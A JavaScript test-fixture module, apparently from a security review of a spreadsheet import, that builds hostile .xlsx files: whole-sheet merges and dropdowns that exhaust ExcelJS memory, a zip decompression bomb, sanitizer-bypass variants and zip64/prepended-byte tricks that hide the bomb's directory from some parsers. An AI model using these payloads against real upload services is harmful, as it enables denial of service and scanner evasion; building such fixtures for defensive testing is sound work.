// Small .xlsx files made to hurt whoever opens them, from the security review
// of the list import: each is a few kilobytes and once took gigabytes.
const ExcelJS = require('exceljs');
const JSZip = require('jszip');

const EVERY_CELL = 'A1:XFD1048576';

/** An ordinary workbook: a heading row and one student. */
async function plain() {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet('S');
  ws.addRow(['Name', 'Grade']);
  ws.addRow(['Test A', '3']);
  return Buffer.from(await wb.xlsx.writeBuffer());
}

async function changed(part, change) {
  const zip = await JSZip.loadAsync(await plain());
  zip.file(part, change(await zip.file(part).async('string')));
  return zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE', compressionOptions: { level: 9 } });
}
const afterData = (xml) => changed('xl/worksheets/sheet1.xml', (x) => x.replace('</sheetData>', `</sheetData>${xml}`));
const dropdown = (sqref) => afterData(`<dataValidations count="1"><dataValidation type="list" sqref="${sqref}"><formula1>"a,b"</formula1></dataValidation></dataValidations>`);

/** Ranges ExcelJS would make an object for every cell of. */
const RANGES = {
  'a merge over the whole sheet': () => afterData('<mergeCells count="1"><mergeCell ref="A5:XFD1048576"/></mergeCells>'),
  'a merge of a whole column': () => afterData('<mergeCells count="1"><mergeCell ref="D1:D1048576"/></mergeCells>'),
  'a dropdown on the whole sheet': () => dropdown('B1:XFD1048576'),
  'a dropdown on a whole column': () => dropdown('B2:B1048576'),
  'a named range over the whole sheet': () => changed('xl/workbook.xml', (x) => x.replace('</sheets>', `</sheets><definedNames><definedName name="_xlnm.Print_Area" localSheetId="0">S!$A$1:$XFD$1048576</definedName><definedName name="all">S!${EVERY_CELL}</definedName></definedNames>`)),
};

/** A sheet that unfolds to `mb` megabytes of spaces. */
const bomb = (mb = 60) => changed('xl/worksheets/sheet1.xml', (x) => x.replace('</sheetData>', `${' '.repeat(mb * 1024 * 1024)}</sheetData>`));

/** What got past a cleaner made of patterns: a ">" inside a quote, a tag put together by taking another away, tags that never end. */
const MERGE_ALL = '<mergeCells count="1"><mergeCell a=">" ref="A5:XFD1048576"/></mergeCells>';
const DROPDOWN_ALL = '<dataValidations count="1"><dataValidation type="list" sqref="B1:XFD1048576"><formula1>"a,b"</formula1></dataValidation></dataValidations>';
const sheet = (change) => changed('xl/worksheets/sheet1.xml', change);
const book = (change) => changed('xl/workbook.xml', change);
const BYPASSES = {
  'a merge after a tag that ends the cells early': () => sheet((x) => x.replace('<sheetData>', `<sheetData><foo></foo>${MERGE_ALL}`)),
  'a merge among the cells': () => sheet((x) => x.replace('</sheetData>', `${MERGE_ALL}</sheetData>`)),
  'a merge in what is left out and never closed': () => sheet((x) => x.replace('<sheetData>', `<sheetData><extLst><extLst>${MERGE_ALL}</extLst>`)),
  'a dropdown between two sets of cells': () => sheet((x) => x.replace('<sheetData>', `<sheetData a=">"/>${DROPDOWN_ALL}<sheetData>`)),
  'a merge between two sets of cells': () => sheet((x) => x.replace('<sheetData>', `<sheetData a=">"/>${MERGE_ALL}<sheetData>`)),
  'a named range put together by stripping': () => book((x) => x.replace('</sheets>', '</sheets><defined<definedNames></definedNames>Names><definedName name="all">S!$A$1:$XFD$1048576</definedName></definedNames>')),
  '700,000 row tags that never end': () => sheet((x) => x.replace('</worksheet>', `${'<row '.repeat(700000)}</worksheet>`)),
  '700,000 name tags that never end': () => book((x) => x.replace('</workbook>', `${'<definedNames '.repeat(700000)}</workbook>`)),
  'a merge hidden in an entity': () => sheet((x) => x.replace('</sheetData>', '</sheetData><mergeCells><mergeCell ref="A5&#58;XFD1048576"/></mergeCells>')),
};

/** The same small list as Excel itself writes it: everything around the cells that a real file carries. */
const asExcel = async () => {
  const zip = await JSZip.loadAsync(await book((x) => x
    .replace(/<workbook[^>]*>/, '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" mc:Ignorable="x15 xr" xmlns:x15="http://schemas.microsoft.com/office/spreadsheetml/2010/11/main" xmlns:xr="http://schemas.microsoft.com/office/spreadsheetml/2014/revision"><fileVersion appName="xl" lastEdited="7" lowestEdited="7" rupBuild="28130"/><mc:AlternateContent xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006"><mc:Choice Requires="x15"><x15ac:absPath url="/Users/x/" xmlns:x15ac="http://schemas.microsoft.com/office/spreadsheetml/2010/11/ac"/></mc:Choice></mc:AlternateContent>')
    .replace('</sheets>', '</sheets><definedNames><definedName name="_xlnm._FilterDatabase" localSheetId="0" hidden="1">S!$A$1:$B$2</definedName></definedNames>')
    .replace('</workbook>', '<extLst><ext uri="{140A7094-0E35-4892-8432-C4D2E57EDEB5}" xmlns:x15="http://schemas.microsoft.com/office/spreadsheetml/2010/11/main"><x15:workbookPr chartTrackingRefBase="1"/></ext></extLst></workbook>')));
  const part = 'xl/worksheets/sheet1.xml';
  zip.file(part, `\ufeff${(await zip.file(part).async('string'))
    .replace(/<worksheet[^>]*>/, '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" mc:Ignorable="x14ac xr" xmlns:x14ac="http://schemas.microsoft.com/office/spreadsheetml/2009/9/ac" xmlns:xr="http://schemas.microsoft.com/office/spreadsheetml/2014/revision" xr:uid="{00000000-0001-0000-0000-000000000000}">')
    .replace('</sheetData>', '</sheetData><autoFilter ref="A1:B2"/><conditionalFormatting sqref="B2:B1048576"><cfRule type="duplicateValues" dxfId="0" priority="1"/></conditionalFormatting><dataValidations count="1"><dataValidation type="list" allowBlank="1" sqref="B2:B1048576"><formula1>"1,2,3"</formula1></dataValidation></dataValidations><hyperlinks><hyperlink ref="A2" r:id="rId9"/></hyperlinks><pageMargins left="0.7" right="0.7" top="0.75" bottom="0.75" header="0.3" footer="0.3"/><extLst><ext uri="{CCE6A557-97BC-4b89-ADB6-D9C93CAAB3DF}"/></extLst>')}`);
  return zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
};
/** And as Google Sheets does: an empty list of names, and merges. */
const asGoogle = async () => {
  const zip = await JSZip.loadAsync(await book((x) => x.replace('</sheets>', '</sheets><definedNames/>')));
  const part = 'xl/worksheets/sheet1.xml';
  zip.file(part, (await zip.file(part).async('string')).replace('</sheetData>', '</sheetData><mergeCells count="1"><mergeCell ref="D1:E1"/></mergeCells><drawing r:id="rId1"/>'));
  return zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
};

const END = Buffer.from('PK\u0005\u0006', 'latin1');
function parts(zip) {
  const end = zip.lastIndexOf(END);
  const [count, size, offset] = [zip.readUInt16LE(end + 10), zip.readUInt32LE(end + 12), zip.readUInt32LE(end + 16)];
  const directory = zip.subarray(offset, offset + size);
  let harmless;
  for (let at = 0, i = 0; i < count; i += 1) {
    const name = directory.toString('utf8', at + 46, at + 46 + directory.readUInt16LE(at + 28));
    const length = 46 + directory.readUInt16LE(at + 28) + directory.readUInt16LE(at + 30) + directory.readUInt16LE(at + 32);
    if (name === 'xl/workbook.xml') harmless = Buffer.from(directory.subarray(at, at + length));
    at += length;
  }
  return { count, size, offset, files: zip.subarray(0, offset), directory, harmless };
}
function endRecord({ entries, size, offset, disk = 0 }) {
  const end = Buffer.alloc(22);
  END.copy(end);
  end.writeUInt16LE(disk, 4); end.writeUInt16LE(entries, 8); end.writeUInt16LE(entries, 10); end.writeUInt32LE(size, 12); end.writeUInt32LE(offset, 16);
  return end;
}

/** Two directories: the ordinary end record shows a harmless one, a zip64 record the bomb's. */
async function bombBehindZip64(mb) {
  const { count, size, offset, files, directory, harmless } = parts(await bomb(mb));
  const real = offset + harmless.length;
  const record = Buffer.alloc(56);
  record.write('PK\u0006\u0006', 0, 'latin1');
  record.writeBigUInt64LE(44n, 4); record.writeUInt16LE(45, 12); record.writeUInt16LE(45, 14);
  record.writeBigUInt64LE(BigInt(count), 24); record.writeBigUInt64LE(BigInt(count), 32); record.writeBigUInt64LE(BigInt(size), 40); record.writeBigUInt64LE(BigInt(real), 48);
  const locator = Buffer.alloc(20);
  locator.write('PK\u0006\u0007', 0, 'latin1');
  locator.writeBigUInt64LE(BigInt(real + size), 8); locator.writeUInt32LE(1, 16);
  return Buffer.concat([files, harmless, directory, record, locator, endRecord({ entries: 1, size: harmless.length, offset, disk: 0xffff })]);
}

/** Bytes in front, so that one reader finds the harmless directory where another corrects itself to the bomb's. */
async function bombBehindExtraBytes(mb) {
  const { size, files, directory, harmless } = parts(await bomb(mb));
  const pad = Buffer.alloc(harmless.length);
  pad.write('PK\u0003\u0004', 0, 'latin1');
  harmless.writeUInt32LE(harmless.readUInt32LE(42) + pad.length, 42);
  return Buffer.concat([pad, files, harmless, directory, endRecord({ entries: 1, size, offset: pad.length + files.length })]);
}

module.exports = { plain, RANGES, BYPASSES, asExcel, asGoogle, bomb, bombBehindZip64, bombBehindExtraBytes, changed };
